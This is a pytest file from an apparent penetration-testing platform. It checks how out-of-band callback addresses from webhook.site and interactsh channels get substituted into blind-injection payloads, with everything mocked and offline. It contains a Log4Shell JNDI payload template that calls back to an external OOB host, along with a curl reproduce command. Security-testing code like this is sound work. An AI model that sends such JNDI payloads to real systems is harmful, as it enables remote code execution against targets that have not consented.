# -*- coding: utf-8 -*-
# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (c) 2026 VULNCLAW Authors (see README & LICENSE)
# This file is part of VULNCLAW / pentest_platform.
"""URL 型 OOB 通道的带外地址拼接守卫（离线，全 mock，不触网）。

背景（2026-10-05 实测缺陷，已修）
--------------------------------
``OOBChannel.request_domain()`` 对 **URL 型**通道（webhook.site）返回的是
``host/<uuid>`` 形态（**不是**域名，见 ``oob_channel.py`` 的 ``_request_webhook_domain``
注释：该通道无域名概念）。此时按 DNS 模板 ``{token}.{domain}`` 自拼会得到
``tok1.webhook.site/<uuid>`` —— 既不是合法主机名、也投递不到该 token 的收件箱，
结果是**盲打静默失效**（假阴性，不是误报，所以历史各轮"OOB 无回调"结论不可信）。

权威口径（本测试锁定的契约）
--------------------------
1. ``OOBChannel.dns_label(token)``：URL 型 / selfhost 通道返回 **None**（无 DNS 型回调）；
2. ``OOBChannel.make_probe()['dns']`` 已用 ``dns_label(token) or interaction_url(token,'http')``
   兜底 ⇒ 调用方**必须消费这个槽位**，不得拿 ``probe['domain']`` 自行拼 DNS 名；
3. ``framework_zero_day_engines._run_oob_scan`` 的 ``{OBS_DNS}`` 替换结果必须**可投递**。

为什么单独立文件：``tests/test_z24_oob_evidence.py`` 的假 probe 没有 ``dns`` 键
且 ``domain="oast.pro"`` 不含 ``/`` ⇒ 对该缺陷**零检测力**（实测：缺陷版与修复版
88 个用例全绿）。见铁律 4「拿掉被守护的那行，测试会红吗？」。
"""
import pytest

from vulnclaw.core.oob_channel import OOBChannel
import vulnclaw.engines.framework_zero_day_engines as fwk


# ============================================================
# 1. 权威口径：dns_label / make_probe 对 URL 型通道的契约
# ============================================================
def _channel(provider: str, domain: str, uuid: str = ""):
    """构造一个不触网的通道实例（直接注入已解析状态，跳过 request_domain）。"""
    ch = OOBChannel(provider=provider)
    ch._domain = domain
    ch._resolved_provider = provider
    ch._wh_uuid = uuid
    return ch


def test_dns_label_is_none_for_url_provider():
    """URL 型通道没有 DNS 形态 ⇒ dns_label 必须返回 None（不得伪造主机名）。"""
    ch = _channel("webhook", "webhook.site/8f2c-uuid", uuid="8f2c-uuid")
    assert ch.dns_label("tok1") is None


def test_dns_label_is_token_subdomain_for_dns_provider():
    """DNS 型通道（interactsh/dnslog）保持 <token>.<domain> 形态（防回归）。"""
    ch = _channel("interactsh", "oast.pro")
    assert ch.dns_label("tok1") == "tok1.oast.pro"


@pytest.mark.asyncio
async def test_make_probe_dns_slot_is_deliverable_for_url_provider():
    """make_probe 的 dns 槽对 URL 型通道必须回退成可投递的回调 URL。"""
    ch = _channel("webhook", "webhook.site/8f2c-uuid", uuid="8f2c-uuid")
    probe = await ch.make_probe("https")
    assert probe is not None
    assert probe["domain"] == "webhook.site/8f2c-uuid"
    assert str(probe["dns"]).startswith("http")
    assert "tok1" not in str(probe["dns"]).split("webhook.site", 1)[0]


@pytest.mark.asyncio
async def test_make_probe_dns_slot_is_host_for_dns_provider():
    ch = _channel("interactsh", "oast.pro")
    probe = await ch.make_probe("https")
    assert probe["dns"] == probe["token"] + ".oast.pro"


# ============================================================
# 2. _run_oob_scan 的 {OBS_DNS} 替换必须可投递
# ============================================================
_BUILDS = []


def _build_recorder(*a, **k):
    _BUILDS.append(a)
    return "atk://x"


async def _get_recorder(*a, **k):
    return None


class _FakeChannel:
    """可控假通道：make_probe 返回指定 probe，命中一条回调。"""

    def __init__(self, probe):
        self._probe = probe

    async def make_probe(self, scheme):
        return self._probe

    async def wait_for_interaction(self, token, timeout=None, interval=None, target=""):
        from vulnclaw.core.oob_channel import OOBInteraction

        return [OOBInteraction(token=token, protocol="http", tag="http", time="",
                               extra={"timestamp": "2026-10-05 00:00:00"})]


def _install(monkeypatch, probe):
    import vulnclaw.core.oob_channel as oc

    monkeypatch.setattr(oc, "OOBChannel", lambda *a, **k: _FakeChannel(probe))
    # 熔断/本地回环：显式打桩，保证走远端分支且与本机状态无关
    monkeypatch.setattr(oc, "is_oob_blocked", lambda *a, **k: False)
    monkeypatch.setattr(oc, "local_oob_ldap_base", lambda: "")
    monkeypatch.setattr(fwk, "build_attack_url", _build_recorder)
    monkeypatch.setattr(fwk, "async_get", _get_recorder)
    monkeypatch.setattr(fwk, "enrich_finding", lambda d: d)
    _BUILDS.clear()
    fwk._OOB_ATTEMPTED.clear()


@pytest.fixture(autouse=True)
def _clean(monkeypatch):
    from vulnclaw.config import settings

    monkeypatch.setattr(settings, "oob_base_url", "")  # 强制走远端分支
    _BUILDS.clear()
    fwk._OOB_ATTEMPTED.clear()
    yield
    _BUILDS.clear()
    fwk._OOB_ATTEMPTED.clear()


async def _run(monkeypatch, probe):
    _install(monkeypatch, probe)
    return await fwk._run_oob_scan(
        engine_name="Log4Shell", url="https://target.example/app", param="p",
        parsed_query="p=x", session=None,
        payload_templates=["${jndi:dns://{OBS_DNS}/a}"],
        type_label="Log4Shell", evidence_note="note", recommendation="r", oob_wait=1,
    )


@pytest.mark.asyncio
async def test_obs_dns_is_deliverable_for_url_provider(monkeypatch):
    """URL 型通道：{OBS_DNS} 必须替换成含 http 的可投递地址，且不得出现 <token>.<host> 形式。"""
    probe = {"domain": "webhook.site/8f2c-uuid", "provider": "webhook", "token": "tok1",
             "url": "https://webhook.site/8f2c-uuid/tok1",
             "dns": "https://webhook.site/8f2c-uuid/tok1"}
    res = await _run(monkeypatch, probe)
    assert res is not None
    assert len(_BUILDS) == 1
    payload = _BUILDS[0][2]
    assert "http" in payload, f"带外地址不可投递: {payload}"
    assert "tok1.webhook.site" not in payload, f"仍在按 DNS 模板自拼: {payload}"
    # 复现命令同样不得拼出 http://https://... 这类畸形串
    assert "http://https://" not in str(res["oob_evidence"]["reproduce"])


@pytest.mark.asyncio
async def test_obs_dns_unchanged_for_dns_provider(monkeypatch):
    """DNS 型通道：<token>.<domain> 形态保持不变（修复不得回归）。"""
    probe = {"domain": "oast.pro", "provider": "interactsh", "token": "tok1",
             "url": "https://tok1.oast.pro/", "dns": "tok1.oast.pro"}
    res = await _run(monkeypatch, probe)
    assert res is not None
    payload = _BUILDS[0][2]
    assert "tok1.oast.pro" in payload
    assert res["oob_evidence"]["reproduce"] == "curl -s --max-time 5 'http://tok1.oast.pro/'"
